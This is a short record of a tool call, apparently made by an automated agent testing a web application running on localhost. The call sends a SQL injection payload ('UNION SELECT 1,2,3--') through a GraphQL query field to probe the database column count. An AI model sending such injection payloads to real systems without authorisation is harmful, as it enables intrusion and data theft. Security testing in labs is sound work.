# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, success if UNION with 3 columns returns data or different error than column mismatch","directly_call_identifier":"sqli_union_col3","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"body":"{\"query\":\"{ jobs(jobType: \\\"normal' UNION SELECT 1,2,3-- \\\") { id type } }\"}","content-type":"application/json","https":"auto","method":"POST","redirect-times":0,"show-request":"no","timeout":15,"url":"http://127.0.0.1:32809/graphql/"}}
```

